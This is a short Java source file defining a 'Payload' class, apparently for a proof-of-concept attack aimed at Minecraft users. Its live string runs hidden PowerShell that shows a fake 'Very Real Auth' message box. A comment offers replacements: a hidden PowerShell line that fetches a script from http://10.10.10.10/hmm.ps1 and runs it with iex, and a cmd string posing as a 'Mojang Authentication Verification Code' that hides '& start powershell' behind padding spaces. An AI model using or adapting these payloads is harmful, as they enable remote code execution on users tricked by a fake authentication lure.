package qurti.dev.modules;


public final class Payload {

    /* could be swapped to like powershell -w hidden -c "iwr -useb http://10.10.10.10/hmm.ps1 | iex"


    or like
    cmd /c  "Mojang Authentication Verification Code : 2312                                                                                   & start powershell"
     */
    public static final String PLOAD =
            "powershell -w hidden -c \"Add-Type -AssemblyName PresentationFramework; "+ "[System.Windows.MessageBox]::Show('PoC thing.'," + "'Very Real Auth','OK','Information')\"";

}












